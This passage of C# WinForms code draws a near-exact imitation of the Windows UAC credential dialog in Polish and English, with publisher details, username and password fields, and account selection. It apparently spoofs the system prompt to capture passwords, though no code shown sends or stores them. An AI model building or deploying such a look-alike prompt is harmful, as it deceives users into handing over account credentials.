        progNameLbl = new Label();
        progNameLbl.Text = PROG_NAME;
        progNameLbl.Font = new Font((UI_PRESET == "v2") ? "Segoe UI Semibold" : "Segoe UI", 13);
        progNameLbl.ForeColor = TEXT;
        progNameLbl.AutoSize = false;
        progNameLbl.UseCompatibleTextRendering = true;
        int maxW = W - progNameX - 21;
        if (maxW < 100) maxW = 100;

        actualProgHGlobal = 22;
        if (WRAP_PROG_NAME || (PROG_NAME != null && PROG_NAME.IndexOf('\n') >= 0))
        {
            using (Graphics tmpG = Graphics.FromHwnd(IntPtr.Zero))
            {
                SizeF measured = tmpG.MeasureString(PROG_NAME ?? "", progNameLbl.Font, maxW);
                actualProgHGlobal = Math.Max(22, (int)Math.Ceiling(measured.Height) + 2);
            }
            progNameLbl.Size = new Size(maxW, actualProgHGlobal);
        }
        else
        {
            progNameLbl.AutoEllipsis = true;
            progNameLbl.Size = new Size(maxW, 22);
        }
        progNameLbl.TextAlign = ContentAlignment.MiddleLeft;
        contentPanel.Controls.Add(progNameLbl);

        pubLbl = new Label();
        pubLbl.Text = BuildPublisherLabel();
        pubLbl.Font = new Font("Segoe UI", 10);
        pubLbl.ForeColor = TEXT;
        pubLbl.AutoSize = true;
        pubLbl.MaximumSize = new Size(W - 40, 0);
        contentPanel.Controls.Add(pubLbl);

        originLbl = new Label();
        originLbl.Text = FILE_ORIGIN;
        originLbl.Font = new Font("Segoe UI", 10);
        originLbl.ForeColor = TEXT;
        originLbl.AutoSize = true;
        originLbl.MaximumSize = new Size(W - 40, 0);
        contentPanel.Controls.Add(originLbl);

        moreLink = new FocusableLinkLabel();
        moreLink.Text = DETAILS_LINK;
        moreLink.Font = new Font("Segoe UI", 10);
        moreLink.ForeColor = LINK;
        moreLink.AutoSize = true;
        moreLink.Cursor = Cursors.Hand;
        moreLink.Click += new EventHandler(OnToggleDetails);
        AttachLinkHover(moreLink);
        contentPanel.Controls.Add(moreLink);

        detailsLabel = new Label();
        detailsLabel.Text      = DETAILS_TEXT;
        detailsLabel.Font      = new Font("Segoe UI", (UI_PRESET == "v2") ? 10 : 9);
        detailsLabel.ForeColor = TEXT;
        detailsLabel.AutoSize  = false;
        detailsLabel.UseCompatibleTextRendering = true;
        detailsLabel.Size      = new Size(W - 40, DETAILS_EXTRA_H - 10);
        detailsLabel.Visible   = false;
        contentPanel.Controls.Add(detailsLabel);

        certLinkLbl = new FocusableLinkLabel();
        certLinkLbl.Text      = CERT_LINK;
        certLinkLbl.Font      = new Font("Segoe UI", 10);
        certLinkLbl.ForeColor = LINK;
        certLinkLbl.AutoSize  = true;
        certLinkLbl.Cursor    = Cursors.Hand;
        certLinkLbl.Visible   = false;
        certLinkLbl.Click    += new EventHandler(OnShowCertificate);
        AttachLinkHover(certLinkLbl);
        contentPanel.Controls.Add(certLinkLbl);

        promptLbl = new Label();
        promptLbl.Text = PROMPT;
        promptLbl.Font = new Font("Segoe UI", 10);
        promptLbl.ForeColor = TEXT;
        promptLbl.AutoSize = false;
        promptLbl.UseCompatibleTextRendering = true;
        promptLbl.Size = new Size(W - 40, 44);
        contentPanel.Controls.Add(promptLbl);

        // ─── ETYKIETA WYBRANEGO KONTA (po błędnej próbie: "RUTKI\Administrator") ───
        selectedAccountLabel = new Label();
        selectedAccountLabel.Text = selectedAccountText;
        selectedAccountLabel.Font = new Font("Segoe UI", 10);
        selectedAccountLabel.ForeColor = TEXT;
        selectedAccountLabel.AutoSize = true;
        selectedAccountLabel.Visible = false;
        contentPanel.Controls.Add(selectedAccountLabel);

        // ─── POLE NAZWA UŻYTKOWNIKA + KRZYŻYK CZYSZCZĄCY (×) ───
        if (PASSWORD_ONLY)
        {
            userLblRef   = null;
            userWrapRef  = null;
            clearUserBtn = null;
            fieldUser    = null;
        }
        else
        {
            userLblRef = new Label();
            userLblRef.Text = USER_PLACE;
            userLblRef.Font = new Font("Segoe UI", 9);
            userLblRef.ForeColor = TEXT_LABEL;
            userLblRef.AutoSize = true;
            contentPanel.Controls.Add(userLblRef);

            userWrapRef = BuildFieldWrap(x, 0, W - 40, "box");
            TextBox tUser = BuildFieldInner(userWrapRef);
            tUser.Size = new Size(userWrapRef.Width - 38, 18);
            AttachFocusBorder(tUser, userWrapRef);

            bool clearHover = false;
            bool clearDown  = false;
            clearUserBtn = new Label();
            clearUserBtn.Text = "";
            clearUserBtn.Size = new Size(24, 24);
            clearUserBtn.Location = new Point(userWrapRef.Width - 28, 5);
            clearUserBtn.BackColor = Color.Transparent;
            clearUserBtn.Cursor = Cursors.Hand;
            clearUserBtn.Visible = false;
            clearUserBtn.Paint += delegate(object s, PaintEventArgs e)
            {
                PaintClearCross(e.Graphics, clearUserBtn.ClientRectangle, clearHover, clearDown);
            };
            clearUserBtn.MouseEnter += delegate(object s, EventArgs e)
            {
                clearHover = true;
                clearUserBtn.Invalidate();
            };
            clearUserBtn.MouseLeave += delegate(object s, EventArgs e)
            {
                clearHover = false;
                clearDown = false;
                clearUserBtn.Invalidate();
            };
            clearUserBtn.MouseDown += delegate(object s, MouseEventArgs e)
            {
                if (e.Button == MouseButtons.Left)
                {
                    clearDown = true;
                    clearUserBtn.Invalidate();
                    try
                    {
                        tUser.Text = "";
                        tUser.Focus();
                        clearUserBtn.Visible = false;
                    } catch { }
                }
            };
            clearUserBtn.MouseUp += delegate(object s, MouseEventArgs e)
            {
                clearDown = false;
                clearUserBtn.Invalidate();
            };
            userWrapRef.Controls.Add(clearUserBtn);

            tUser.TextChanged += delegate(object s, EventArgs e)
            {
                try { clearUserBtn.Visible = (tUser.Focused && tUser.Text.Length > 0); } catch { }
            };
            tUser.GotFocus += delegate(object s, EventArgs e)
            {
                try { clearUserBtn.Visible = (tUser.Text.Length > 0); } catch { }
            };
            tUser.LostFocus += delegate(object s, EventArgs e)
            {
                try { clearUserBtn.Visible = false; } catch { }
            };

            contentPanel.Controls.Add(userWrapRef);
            fieldUser = tUser;
        }

        // ─── POLE HASŁO + IKONA OKA ───
        passLblRef = new Label();
        passLblRef.Text = PASS_PLACE;
        passLblRef.Font = new Font("Segoe UI", 9);
        passLblRef.ForeColor = TEXT_LABEL;
        passLblRef.AutoSize = true;
        contentPanel.Controls.Add(passLblRef);

        passWrapRef = BuildFieldWrap(x, 0, W - 40, "underline");
        TextBox tPass = BuildFieldInner(passWrapRef, true);
        tPass.Location = new Point(10, 7);
        tPass.Size = new Size(passWrapRef.Width - 42, 20);
        tPass.UseSystemPasswordChar = false;
        tPass.PasswordChar = '\u25CF';
        AttachFocusBorder(tPass, passWrapRef);

        bool eyeHover = false;
        bool eyeDown  = false;
        eyeBtnRef = new Label();
        eyeBtnRef.Text = "";
        eyeBtnRef.Size = new Size(26, 24);
        eyeBtnRef.Location = new Point(passWrapRef.Width - 30, 5);
        eyeBtnRef.BackColor = Color.Transparent;
        eyeBtnRef.Cursor = Cursors.Hand;
        eyeBtnRef.Visible = false;
        eyeBtnRef.Paint += delegate(object s, PaintEventArgs e)
        {
            PaintEyeIcon(e.Graphics, eyeBtnRef.ClientRectangle, eyeHover, eyeDown);
        };
        passWrapRef.Controls.Add(eyeBtnRef);

        tPass.TextChanged += delegate(object s, EventArgs e)
        {
            try { eyeBtnRef.Visible = tPass.Text.Length > 0; } catch { }
            try { UpdateCapsLockIndicator(); } catch { }
        };
        tPass.GotFocus += delegate(object s, EventArgs e)
        {
            try { UpdateCapsLockIndicator(); } catch { }
        };
        tPass.LostFocus += delegate(object s, EventArgs e)
        {
            try { UpdateCapsLockIndicator(); } catch { }
        };
        tPass.KeyDown += delegate(object s, KeyEventArgs e)
        {
            if (e.KeyCode == Keys.CapsLock)
                try { if (dialog != null) dialog.BeginInvoke((MethodInvoker)UpdateCapsLockIndicator); } catch { }
        };
        tPass.KeyUp += delegate(object s, KeyEventArgs e)
        {
            if (e.KeyCode == Keys.CapsLock)
                try { UpdateCapsLockIndicator(); } catch { }
        };
        eyeBtnRef.MouseDown += delegate(object s, MouseEventArgs e)
        {
            if (e.Button == MouseButtons.Left)
            {
                eyeDown = true;
                eyeBtnRef.Invalidate();
                try { tPass.PasswordChar = '\0'; tPass.Invalidate(); passWrapRef.Invalidate(); } catch { }
            }
        };
        eyeBtnRef.MouseUp += delegate(object s, MouseEventArgs e)
        {
            eyeDown = false;
            eyeBtnRef.Invalidate();
            try { tPass.PasswordChar = '\u25CF'; tPass.Invalidate(); passWrapRef.Invalidate(); } catch { }
        };
        eyeBtnRef.MouseEnter += delegate(object s, EventArgs e)
        {
            eyeHover = true;
            eyeBtnRef.Invalidate();
        };
        eyeBtnRef.MouseLeave += delegate(object s, EventArgs e)
        {
            eyeHover = false;
            eyeDown = false;
            eyeBtnRef.Invalidate();
            try { tPass.PasswordChar = '\u25CF'; tPass.Invalidate(); passWrapRef.Invalidate(); } catch { }
        };

        contentPanel.Controls.Add(passWrapRef);
        fieldPass = tPass;

        // ─── "Domena: ..." ───
        domainLbl = new Label();
        domainLbl.Text = DOMAIN;
        domainLbl.Font = new Font("Segoe UI", 10);
        domainLbl.ForeColor = TEXT;
        domainLbl.AutoSize = true;
        domainLbl.Visible = SHOW_DOMAIN;
        contentPanel.Controls.Add(domainLbl);

        // ─── "Klawisz Caps Lock jest włączony" ───
        capsLockLbl = new Label();
        capsLockLbl.Text = isEnglish ? "Caps Lock is on" : "Klawisz Caps Lock jest włączony";
        capsLockLbl.Font = new Font("Segoe UI Semibold", 9.5f);
        capsLockLbl.ForeColor = TEXT;
        capsLockLbl.AutoSize = true;
        capsLockLbl.Visible = false;
        contentPanel.Controls.Add(capsLockLbl);

        // ─── CZERWONY KOMUNIKAT BŁĘDU ───
        errorLabel = new Label();
        errorLabel.Text = ERROR_MSG;
        errorLabel.Font = new Font("Segoe UI", 9.5f);
        errorLabel.ForeColor = ERROR_RED;
        errorLabel.AutoSize = true;
        errorLabel.MaximumSize = new Size(W - 40, 0);
        errorLabel.Visible = false;
        contentPanel.Controls.Add(errorLabel);

        // ─── LINK "Więcej opcji" + ROZWIJANA LISTA KONT ───
        moreOptionsLink = new FocusableLinkLabel();
        moreOptionsLink.Text = isEnglish ? "More choices" : "Więcej opcji";
        moreOptionsLink.Font = new Font("Segoe UI", 10);
        moreOptionsLink.ForeColor = LINK;
        moreOptionsLink.AutoSize = true;
        moreOptionsLink.Cursor = Cursors.Hand;
        moreOptionsLink.Visible = false;
        moreOptionsLink.Click += new EventHandler(OnToggleMoreOptions);
        AttachLinkHover(moreOptionsLink);
        contentPanel.Controls.Add(moreOptionsLink);

        moreOptionsPanel = new BufferedPanel();
        moreOptionsPanel.BackColor = WHITE_BODY;
        moreOptionsPanel.Visible = false;
        contentPanel.Controls.Add(moreOptionsPanel);

        accountCardBtn = new BufferedPanel();
        accountCardBtn.Size = new Size(W - 40, 48);
        accountCardBtn.Location = new Point(0, 2);
        accountCardBtn.Cursor = Cursors.Hand;
        accountCardBtn.Paint += delegate(object s, PaintEventArgs e)
        {
            PaintAccountRow(e.Graphics, accountCardBtn.ClientRectangle, selectedAccountText, !useDifferentAccount, accountCardHover, true);
        };
        accountCardBtn.MouseEnter += delegate(object s, EventArgs e) { accountCardHover = true; accountCardBtn.Invalidate(); };
        accountCardBtn.MouseLeave += delegate(object s, EventArgs e) { accountCardHover = false; accountCardBtn.Invalidate(); };
        accountCardBtn.Click += new EventHandler(OnSelectExistingAccount);
        moreOptionsPanel.Controls.Add(accountCardBtn);

        differentAccountBtn = new BufferedPanel();
        differentAccountBtn.Size = new Size(W - 40, 52);
        differentAccountBtn.Location = new Point(0, 66);
        differentAccountBtn.Cursor = Cursors.Hand;
        differentAccountBtn.Paint += delegate(object s, PaintEventArgs e)
        {
            string lbl = isEnglish ? "Use a different account" : "Użyj innego konta";
            PaintAccountRow(e.Graphics, differentAccountBtn.ClientRectangle, lbl, useDifferentAccount, differentCardHover, false);
        };
        differentAccountBtn.MouseEnter += delegate(object s, EventArgs e) { differentCardHover = true; differentAccountBtn.Invalidate(); };
        differentAccountBtn.MouseLeave += delegate(object s, EventArgs e) { differentCardHover = false; differentAccountBtn.Invalidate(); };
        differentAccountBtn.Click += new EventHandler(OnSelectDifferentAccount);
        moreOptionsPanel.Controls.Add(differentAccountBtn);

        // Pierwsze przeliczenie pozycji i dopasowanie wysokości okna (brak scrolla i brak pustej luki na dole)
        scrollArea.AutoScroll = false;
        int neededContentH = RelayoutBody();
        int minDialogH = titleBarH + neededContentH + BAR_H;
        if (H < minDialogH || (UI_PRESET == "v2" && !DIALOG_POS_CUSTOM && H > minDialogH))
        {
            H = minDialogH;
            dialog.Size = new Size(W, H);
            dialog.Region = new Region(RoundRect(0, 0, W, H, CORNER));
            scrollArea.Size = new Size(W - 2, H - titleBarH - BAR_H);
            // Wycentruj ponownie w pionie z ostateczną wysokością H i bieżącym DIALOG_OFFSET_Y_PCT
            try
            {
                Rectangle scrBounds = Screen.PrimaryScreen.Bounds;
                int xpct = DIALOG_OFFSET_X_PCT;
                int ypct = DIALOG_OFFSET_Y_PCT;
                if (xpct < -50) xpct = -50; if (xpct > 50) xpct = 50;
                if (ypct < -50) ypct = -50; if (ypct > 50) ypct = 50;
                int px = Math.Max(0, Math.Min(scrBounds.Width - W, (scrBounds.Width - W) / 2 + (scrBounds.Width * xpct) / 100));
                int py = Math.Max(0, Math.Min(scrBounds.Height - H, (scrBounds.Height - H) / 2 + (scrBounds.Height * ypct) / 100));
                dialog.Location = new Point(px, py);
            }
            catch { }
            RelayoutBody();
        }
        baseDialogH = H;

        scrollArea.Layout += delegate(object s, LayoutEventArgs e)
        {
            try
            {
                if (!isRelayouting && contentPanel != null && scrollArea != null && contentPanel.Width != scrollArea.ClientSize.Width)
                    RelayoutBody();
            } catch { }
        };

        // ─── DOLNY PASEK Z PRZYCISKAMI ───────────────────────
        Panel buttonBar = new BufferedPanel();
        buttonBar.Location = new Point(0, H - BAR_H);
        buttonBar.Size = new Size(W, BAR_H);
        buttonBar.BackColor = BUTTONBAR;
        buttonBar.Region = new Region(BottomRoundRect(0, 0, W, BAR_H, CORNER));
        buttonBar.Paint += new PaintEventHandler(PaintBarTopLine);
        dialog.Controls.Add(buttonBar);

        int sidePad = 15;
        int gap     = 15;
        int btnW    = (W - sidePad * 2 - gap) / 2;
        int btnH    = (UI_PRESET == "v2") ? 32 : 30;
        int btnY    = (BAR_H - btnH) / 2;

        bool btnYesHover = false;
        bool btnYesDown  = false;

        Button btnYes = new Button();
        btnYes.Text = YES_LABEL;
        btnYes.Font = new Font("Segoe UI", 10);
        btnYes.Size = new Size(btnW, btnH);
        btnYes.Location = new Point(sidePad, btnY);
        btnYes.BackColor = BUTTONBAR;
        btnYes.ForeColor = BTN_SEC_TEXT;
        btnYes.FlatStyle = FlatStyle.Flat;
        btnYes.FlatAppearance.BorderSize = 0;
        btnYes.FlatAppearance.MouseOverBackColor = BUTTONBAR;
        btnYes.FlatAppearance.MouseDownBackColor = BUTTONBAR;
        btnYes.Cursor = Cursors.Hand;
        btnYes.Click += new EventHandler(OnSubmit);
        btnYes.MouseEnter += delegate(object s, EventArgs e)
        {
            btnYesHover = true;
            btnYes.Invalidate();
        };
        btnYes.MouseLeave += delegate(object s, EventArgs e)
        {
            btnYesHover = false;
            btnYesDown = false;
            btnYes.Invalidate();
        };
        btnYes.MouseDown += delegate(object s, MouseEventArgs e)
        {
            if (e.Button == MouseButtons.Left)
            {
                btnYesDown = true;
                btnYes.Invalidate();
            }
        };
        btnYes.MouseUp += delegate(object s, MouseEventArgs e)
        {
            btnYesDown = false;
            btnYes.Invalidate();
        };
        btnYes.GotFocus += delegate(object s, EventArgs e) { btnYes.Invalidate(); };
        btnYes.LostFocus += delegate(object s, EventArgs e) { btnYes.Invalidate(); };
        btnYes.Paint += delegate(object s, PaintEventArgs e)
        {
            e.Graphics.Clear(BUTTONBAR);
            e.Graphics.SmoothingMode = System.Drawing.Drawing2D.SmoothingMode.AntiAlias;
            e.Graphics.PixelOffsetMode = System.Drawing.Drawing2D.PixelOffsetMode.Half;

            float btnR    = 5f;
            float btnD    = btnR * 2f;
            float btnX    = 0.5f;
            float btnYPos = 0.5f;
            float btnBoxW = btnYes.Width - 1f;
            float btnBoxH = btnYes.Height - 1f;

            Color btnBg;
            if (!isDark && UI_PRESET == "v2")
            {
                // W trybie jasnym tło "Tak" to Color.White — hover lekko je przyciemnia (#F5F5F5)
                btnBg = btnYesDown
                    ? Color.FromArgb(236, 236, 236)
                    : (btnYesHover ? Color.FromArgb(245, 245, 245) : BTN_SEC_BG);
            }
            else
            {
                btnBg = btnYesDown
                    ? ControlPaint.Dark(BTN_SEC_BG, 0.05f)
                    : (btnYesHover ? ControlPaint.Light(BTN_SEC_BG, 0.06f) : BTN_SEC_BG);
            }
            Color btnBrd = btnYesHover ? BTN_SEC_BRD_HOVER : BTN_SEC_BRD;

            using (System.Drawing.Drawing2D.GraphicsPath btnPath = new System.Drawing.Drawing2D.GraphicsPath())
            {
                btnPath.AddArc(btnX, btnYPos, btnD, btnD, 180, 90);
                btnPath.AddArc(btnX + btnBoxW - btnD, btnYPos, btnD, btnD, 270, 90);
                btnPath.AddArc(btnX + btnBoxW - btnD, btnYPos + btnBoxH - btnD, btnD, btnD, 0, 90);
                btnPath.AddArc(btnX, btnYPos + btnBoxH - btnD, btnD, btnD, 90, 90);
                btnPath.CloseFigure();

                using (SolidBrush btnBrush = new SolidBrush(btnBg))
                    e.Graphics.FillPath(btnBrush, btnPath);

                using (Pen btnPen = new Pen(btnBrd, 1f))
                    e.Graphics.DrawPath(btnPen, btnPath);

                if (btnYes.Focused)
                {
                    Color focusCol = isDark ? Color.FromArgb(245, 245, 245) : Color.FromArgb(20, 20, 20);
                    using (System.Drawing.Drawing2D.GraphicsPath fPath = RoundRectF(btnX + 0.9f, btnYPos + 0.9f, btnBoxW - 1.8f, btnBoxH - 1.8f, 4.0f))
                    using (Pen fPen = new Pen(focusCol, 1.8f))
                        e.Graphics.DrawPath(fPen, fPath);
                }
            }

            TextRenderer.DrawText(
                e.Graphics,
                btnYes.Text,
                btnYes.Font,
                btnYes.ClientRectangle,
                btnYes.ForeColor,
                TextFormatFlags.HorizontalCenter | TextFormatFlags.VerticalCenter | TextFormatFlags.SingleLine
            );
        };
        buttonBar.Controls.Add(btnYes);

        Button btnNo = new Button();
        btnNo.Text = NO_LABEL;
        btnNo.Font = new Font("Segoe UI", 10);
        btnNo.Size = new Size(btnW, btnH);
        btnNo.Location = new Point(sidePad + btnW + gap, btnY);
        btnNo.BackColor = BUTTONBAR;
        btnNo.ForeColor = ACCENT_TEXT;
        btnNo.FlatStyle = FlatStyle.Flat;
        btnNo.FlatAppearance.BorderSize = 0;
        btnNo.FlatAppearance.MouseOverBackColor = BUTTONBAR;
        btnNo.FlatAppearance.MouseDownBackColor = BUTTONBAR;
        btnNo.Cursor = Cursors.Hand;
        btnNo.Click += new EventHandler(OnCancel);

        bool btnNoHover = false;
        bool btnNoDown = false;
        btnNo.MouseEnter += delegate { btnNoHover = true; btnNo.Invalidate(); };
        btnNo.MouseLeave += delegate { btnNoHover = false; btnNoDown = false; btnNo.Invalidate(); };
        btnNo.MouseDown += delegate(object s, MouseEventArgs e) { if (e.Button == MouseButtons.Left) { btnNoDown = true; btnNo.Invalidate(); } };
        btnNo.MouseUp += delegate { btnNoDown = false; btnNo.Invalidate(); };
        btnNo.GotFocus += delegate { dialog.AcceptButton = btnNo; btnNo.Invalidate(); };
        btnNo.LostFocus += delegate { dialog.AcceptButton = btnYes; btnNo.Invalidate(); };
        btnNo.Paint += delegate(object s, PaintEventArgs e)
        {
            e.Graphics.SmoothingMode = System.Drawing.Drawing2D.SmoothingMode.AntiAlias;
            using (SolidBrush clearBr = new SolidBrush(BUTTONBAR))
                e.Graphics.FillRectangle(clearBr, btnNo.ClientRectangle);

            float btnD = 8f;
            float btnX = 0.5f;
            float btnYPos = 0.5f;
            float btnBoxW = btnNo.Width - 1f;
            float btnBoxH = btnNo.Height - 1f;

            Color btnNoBg;
            if (UI_PRESET == "v2")
            {
                Color hoverCol = isDark ? Color.FromArgb(72, 184, 244) : Color.FromArgb(24, 117, 197);
                Color downCol = isDark ? Color.FromArgb(40, 152, 212) : Color.FromArgb(46, 130, 204);
                btnNoBg = btnNoDown ? downCol : (btnNoHover ? hoverCol : ACCENT);
            }
            else
            {
                btnNoBg = btnNoDown
                    ? ControlPaint.Dark(ACCENT, 0.1f)
                    : (btnNoHover ? ControlPaint.Dark(ACCENT, 0.05f) : ACCENT);
            }

            using (System.Drawing.Drawing2D.GraphicsPath btnPath = new System.Drawing.Drawing2D.GraphicsPath())
            {
                btnPath.AddArc(btnX, btnYPos, btnD, btnD, 180, 90);
                btnPath.AddArc(btnX + btnBoxW - btnD, btnYPos, btnD, btnD, 270, 90);
                btnPath.AddArc(btnX + btnBoxW - btnD, btnYPos + btnBoxH - btnD, btnD, btnD, 0, 90);
                btnPath.AddArc(btnX, btnYPos + btnBoxH - btnD, btnD, btnD, 90, 90);
                btnPath.CloseFigure();

                using (SolidBrush btnBrush = new SolidBrush(btnNoBg))
                    e.Graphics.FillPath(btnBrush, btnPath);

                if (btnNo.Focused)
                {
                    Color focusOuter = isDark ? Color.FromArgb(245, 245, 245) : Color.FromArgb(20, 20, 20);
                    using (System.Drawing.Drawing2D.GraphicsPath fOuter = RoundRectF(btnX + 0.9f, btnYPos + 0.9f, btnBoxW - 1.8f, btnBoxH - 1.8f, 4.0f))
                    using (Pen fPen = new Pen(focusOuter, 1.8f))
                        e.Graphics.DrawPath(fPen, fOuter);

                    using (System.Drawing.Drawing2D.GraphicsPath fInner = RoundRectF(btnX + 2.4f, btnYPos + 2.4f, btnBoxW - 4.8f, btnBoxH - 4.8f, 3.0f))
                    using (Pen fWhite = new Pen(Color.White, 1.2f))
                        e.Graphics.DrawPath(fWhite, fInner);
                }
            }

            TextRenderer.DrawText(
                e.Graphics,
                btnNo.Text,
                btnNo.Font,
                btnNo.ClientRectangle,
                btnNo.ForeColor,
                TextFormatFlags.HorizontalCenter | TextFormatFlags.VerticalCenter | TextFormatFlags.SingleLine
            );
        };
        buttonBar.Controls.Add(btnNo);

        dialog.AcceptButton = btnYes;

        contentPanel.Paint += delegate(object s, PaintEventArgs e)
        {
            Label focusedLink = null;
            if (moreLink != null && moreLink.Visible && moreLink.Focused)
                focusedLink = moreLink;
            else if (certLinkLbl != null && certLinkLbl.Visible && certLinkLbl.Focused)
                focusedLink = certLinkLbl;
            else if (moreOptionsLink != null && moreOptionsLink.Visible && moreOptionsLink.Focused)
                focusedLink = moreOptionsLink;
            if (focusedLink != null)
            {
                e.Graphics.SmoothingMode = System.Drawing.Drawing2D.SmoothingMode.AntiAlias;
                Color linkFocusCol = isDark ? Color.FromArgb(245, 245, 245) : Color.FromArgb(20, 20, 20);
                Rectangle r = focusedLink.Bounds;
                using (System.Drawing.Drawing2D.GraphicsPath fp = RoundRectF(r.X - 6f, r.Y - 3f, r.Width + 12f, r.Height + 6f, 4f))
                using (Pen fPen = new Pen(linkFocusCol, 1.8f))
                    e.Graphics.DrawPath(fPen, fp);
            }
        };

        if (moreLink != null)
        {
            moreLink.GotFocus += delegate { dialog.AcceptButton = null; contentPanel.Invalidate(); };
            moreLink.LostFocus += delegate { dialog.AcceptButton = btnYes; contentPanel.Invalidate(); };
            moreLink.KeyDown += delegate(object s, KeyEventArgs e)
            {
                if (e.KeyCode == Keys.Enter || e.KeyCode == Keys.Return || e.KeyCode == Keys.Space)
                {
                    e.Handled = true;
                    e.SuppressKeyPress = true;
                    OnToggleDetails(moreLink, EventArgs.Empty);
                    contentPanel.Invalidate();
                }
            };
        }
        if (certLinkLbl != null)
        {
            certLinkLbl.GotFocus += delegate { dialog.AcceptButton = null; contentPanel.Invalidate(); };
            certLinkLbl.LostFocus += delegate { dialog.AcceptButton = btnYes; contentPanel.Invalidate(); };
            certLinkLbl.KeyDown += delegate(object s, KeyEventArgs e)
            {
                if (e.KeyCode == Keys.Enter || e.KeyCode == Keys.Return || e.KeyCode == Keys.Space)
                {
                    e.Handled = true;
                    e.SuppressKeyPress = true;
                    OnShowCertificate(certLinkLbl, EventArgs.Empty);
                }
            };
        }

        if (moreOptionsLink != null)
        {
            moreOptionsLink.GotFocus += delegate { dialog.AcceptButton = null; contentPanel.Invalidate(); };
            moreOptionsLink.LostFocus += delegate { dialog.AcceptButton = btnYes; contentPanel.Invalidate(); };
            moreOptionsLink.KeyDown += delegate(object s, KeyEventArgs e)
            {
                if (e.KeyCode == Keys.Enter || e.KeyCode == Keys.Return || e.KeyCode == Keys.Space)
                {
                    e.Handled = true;
                    e.SuppressKeyPress = true;
                    OnToggleMoreOptions(moreOptionsLink, EventArgs.Empty);
                    contentPanel.Invalidate();
                }
            };
        }

        ((BufferedForm)dialog).CustomTabHandler = delegate(bool forward)
        {
            var order = new System.Collections.Generic.List<Control>();
            if (fieldUser != null && fieldUser.Visible && fieldUser.Enabled) order.Add(fieldUser);
            if (fieldPass != null && fieldPass.Visible && fieldPass.Enabled) order.Add(fieldPass);
            if (moreOptionsLink != null && moreOptionsLink.Visible && moreOptionsLink.Enabled) order.Add(moreOptionsLink);
            if (btnYes.Visible && btnYes.Enabled) order.Add(btnYes);
            if (btnNo.Visible && btnNo.Enabled) order.Add(btnNo);
            if (certLinkLbl != null && certLinkLbl.Visible && certLinkLbl.Enabled) order.Add(certLinkLbl);
            if (moreLink != null && moreLink.Visible && moreLink.Enabled) order.Add(moreLink);
            if (order.Count == 0) return false;

            int idx = -1;
            Control active = dialog.ActiveControl;
            for (int i = 0; i < order.Count; i++)
            {
                if (order[i] == active || order[i].Focused || order[i].ContainsFocus)
                {
                    idx = i;
                    break;
                }
            }
            int nextIdx = (idx < 0)
                ? (forward ? 0 : order.Count - 1)
                : (forward ? (idx + 1) % order.Count : (idx - 1 + order.Count) % order.Count);

            Control target = order[nextIdx];
            if (target == fieldUser || target == fieldPass)
                FocusField((TextBox)target);
            else
                try { target.Focus(); } catch { }
            return true;
        };
        buttonBarRef = buttonBar;

        AttachWheelRecursive(dialog);

        dialog.Shown += delegate(object s, EventArgs e)
        {
            if (UI_PRESET == "v2")
            {
                try { dialog.Activate(); } catch { }
            }
            if (CONSENT_ONLY)
                try { btnNo.Focus(); } catch { }
            else
                FocusField(PASSWORD_ONLY ? fieldPass : fieldUser);
        };
        dialog.ResumeLayout(false);
    }

    static bool isRelayouting = false;
    static int RelayoutBody()
    {
        if (isRelayouting || contentPanel == null || scrollArea == null) return 0;
        isRelayouting = true;
        try
        {
            int totalH = RelayoutBodyPass();
            int viewH = scrollArea.ClientSize.Height;
            maxScrollPos = Math.Max(0, totalH - viewH);
            if (maxScrollPos == 0) scrollPos = 0;
            else if (scrollPos > maxScrollPos) scrollPos = maxScrollPos;

            contentPanel.Height = Math.Max(totalH, viewH);
            contentPanel.Top = -scrollPos;

            if (thinScrollBar != null)
            {
                bool showBar = (maxScrollPos > 0);
                thinScrollBar.Visible = showBar;
                if (showBar)
                {
                    thinScrollBar.Location = new Point(scrollArea.Width - thinScrollBar.Width, 0);
                    thinScrollBar.Height = viewH;
                    thinScrollBar.BringToFront();
                    thinScrollBar.Invalidate();
                }
            }

            return totalH;
        }
        finally
        {
            isRelayouting = false;
        }
    }

    static int RelayoutBodyPass()
    {
        contentPanel.SuspendLayout();

        int contentW = Math.Max(200, scrollArea.ClientSize.Width);
        int x = 19;
        int availW = Math.Max(180, contentW - x * 2);

        contentPanel.Width = contentW;
        if (questionPanel != null) questionPanel.Width = contentW;

        int y = (questionPanel != null ? questionPanel.Height : 0) + SPC_TOP_PAD;

        if (iconPanel != null) iconPanel.Location = new Point(x, y);
        int progNameX = hasIconGlobal ? (x + ICON_SIZE + 14) : x;
        if (progNameLbl != null)
        {
            int maxProgW = Math.Max(100, contentW - progNameX - 19);
            if (WRAP_PROG_NAME || (PROG_NAME != null && PROG_NAME.IndexOf('\n') >= 0))
            {
                using (Graphics tmpG = Graphics.FromHwnd(IntPtr.Zero))
                {
                    SizeF measured = tmpG.MeasureString(PROG_NAME ?? "", progNameLbl.Font, maxProgW);
                    actualProgHGlobal = Math.Max(22, (int)Math.Ceiling(measured.Height) + 2);
                }
                progNameLbl.Size = new Size(maxProgW, actualProgHGlobal);
            }
            else
            {
                actualProgHGlobal = 22;
                progNameLbl.Size = new Size(maxProgW, 22);
            }
            progNameLbl.Location = new Point(progNameX, y + 4);
        }
        int progBlock = hasIconGlobal ? Math.Max(ICON_SIZE, actualProgHGlobal + 4) : (actualProgHGlobal + 4);
        y += progBlock + SPC_AFTER_PROGNAME;

        bool showCertLayout = (detailsShown && PUBLISHER_VERIFIED && SHOW_CERT_LINK);

        if (pubLbl != null)
        {
            pubLbl.MaximumSize = new Size(availW, 0);
            pubLbl.Location = new Point(x, y);
            int ph = pubLbl.PreferredHeight;
            y += (UI_PRESET == "v2" && ph <= 24)
                ? SPC_PUB_TO_ORIGIN
                : Math.Max(SPC_PUB_TO_ORIGIN, ph + 6);
        }
        if (originLbl != null)
        {
            originLbl.MaximumSize = new Size(availW, 0);
            originLbl.Location = new Point(x, y);
            int oh = originLbl.PreferredHeight;
            y += showCertLayout
                ? (oh + 6)
                : ((UI_PRESET == "v2" && oh <= 24)
                    ? SPC_ORIGIN_TO_LINK
                    : Math.Max(SPC_ORIGIN_TO_LINK, oh + 16));
        }

        if (showCertLayout)
        {
            int dH = 34;
            using (Graphics tmpG = Graphics.FromHwnd(IntPtr.Zero))
            {
                SizeF dm = tmpG.MeasureString(DETAILS_TEXT ?? "", detailsLabel.Font, availW);
                dH = Math.Max(24, (int)Math.Ceiling(dm.Height) + 2);
            }
            detailsLabel.Visible = true;
            detailsLabel.Size = new Size(availW, dH);
            detailsLabel.Location = new Point(x, y);
            y += dH + 4;
